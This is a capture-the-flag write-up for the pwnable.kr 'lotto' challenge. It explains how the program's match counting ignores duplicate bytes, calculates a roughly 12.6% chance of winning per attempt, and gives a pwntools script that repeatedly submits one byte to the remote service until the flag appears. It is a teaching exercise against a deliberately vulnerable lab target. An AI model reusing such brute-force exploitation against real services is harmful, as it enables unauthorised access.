# lotto
**Tier**: toddlers-bottle  
**Points:** 2pts  
**Vulnerability:** [CWE-20: Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html)  
**Concepts:** Improper Input Validation  
**Date:** 2026-12-27

> Mommy! I made a lotto program for my homework.  
> do you want to play?  
> [lotto - pwnable.kr](https://pwnable.kr/play/35)

## 1. Recon

The challenge generates six random numbers, takes six bytes of user input, and
checks for matches between the two sets of numbers. The winning condition is to
achieve six matches.

```c 
unsigned char submit[6];

void play(){
    printf("Submit your 6 lotto bytes : ");
    fflush(stdout);
    read(0, submit, 6);

    // ...

    // generate lotto numbers
    int fd = open("/dev/urandom", O_RDONLY);
    if (fd == -1) {
        // fail; error
    }

    unsigned char lotto[6];
    if (read(fd, lotto, 6) != 6) {
        // fail; error
    }

    for (int i = 0; i < 6; i++)
        lotto[i] = (lotto[i] % 45) + 1; // 1 ~ 45

    close(fd);

    // calculate lotto score
    int match = 0;
    for (int i = 0; i < 6; i++)
        for (int j = 0; j < 6; j++)
            if (lotto[i] == submit[j])
                match++;

    // win!
    if (match == 6) {
        // success
    } else {
        // fail
    }
}
```

Above is the simplified snippet of the source code (`lotto.c`), focusing on the
`play` function, which is the core of the program. A few key points in this 
snippet are as follows:

1. Six bytes are read from the standard input. 
2. Six lottery numbers are generated from `/dev/urandom`, meaning it cannot be
   reliably predicted as it is backed by a cryptographically secure pseudorandom 
   number generator[^man-random].
3. The six lottery numbers are constrained from decimal numbers 1 to 45.
4. The matching algorithm does not break from the loop in case a match has been 
   detected for a specific index.

With these details in mind, it can be said that the vulnerability of the program
is that it does not check for duplicate input or duplicate matches. Meaning that
we can simply input the same number six times to maximize our chances of 
winning.

## 2. Exploit

The `help` function of the source code says that the chances of winning this 
game is known to be 1 in 8,145,060 or 0.00001228%, which assumes that no 
duplicates occur. This does not apply in our case because the program does not
guard against duplicate values in the first place. As such, if we were to input
a single value six times, and at least one of the six generated lottery numbers 
happen to match our chosen value, then it would immediately be a win. 

### 2.1. Brute-force viability

The probability of at least one match occurring across the six generated numbers
is as follows[^gfg-joint-probability]:

$$1 - \left(\frac{44}{45}\right)^6 \approx 0.12614$$

Therefore, we can say that our chances of capturing the flag per attempt is 
12.614%. Thus, a brute-force solution is viable, given its chance of success.

### 2.2. Exploit script

Moving forward with the brute-force approach, we make use of Python's `pwntools`
library. 

```python
from pwn import *

# can be any byte from 1 to 45 (or 0x01 to 0x2D)
payload = b"\x16" * 6
```

We start by defining our chosen number, in the form of hexadecimal bytes. Since
the generated lottery numbers closely resemble a uniform distribution, we can
pick any number between 1 to 45. In this case, we will make use of the midpoint,
which is 22 or `0x16`.

```python
io = remote("pwnable.kr", 10011)

i = 0
while True:
    io.recvuntil(b"3. Exit\n")
    io.send(b"1\n") # menu input; 1 for play; scanf() requires newline
    io.recvuntil(b"Submit your 6 lotto bytes : ")
    io.send(payload) # read() reads 6 bytes; no need for newline

    # flush first line "Lotto start!"
    io.recvline()
    # read result line: either "bad luck..." or the flag
    res = io.recvline().decode("utf-8").strip()

    if "bad luck" in res:
        print(f"Attempt {i}: {res}")
        i += 1
    else:
        print(f"Attempt {i}: won!")
        print(f"Flag: {res}")
        break
```

We then establish a connection, followed by a loop that mostly consists of 
parsing server output and repeatedly trying our chosen value against the newly
generated lottery numbers on each attempt. It prints out the results of each 
attempt, and stops execution only when we obtain the flag.

By running this script, we capture the flag like so:
```bash
$ python exploit.py
[+] Opening connection to pwnable.kr on port 10011: Done
Attempt 0: bad luck...
Attempt 1: bad luck...
Attempt 2: bad luck...
Attempt 3: bad luck...
Attempt 4: bad luck...
Attempt 5: bad luck...
Attempt 6: bad luck...
Attempt 7: bad luck...
Attempt 8: bad luck...
Attempt 9: bad luck...
Attempt 10: won!
Flag: [REDACTED]
[*] Closed connection to pwnable.kr port 10011
```

## 3. References

[^gfg-joint-probability]: [GeeksforGeeks - Joint Probability](https://www.geeksforgeeks.org/engineering-mathematics/joint-probability-concept-formula-and-examples/)  
[^man-random]: [Linux man page - random(7)](https://man7.org/linux/man-pages/man7/random.7.html)  
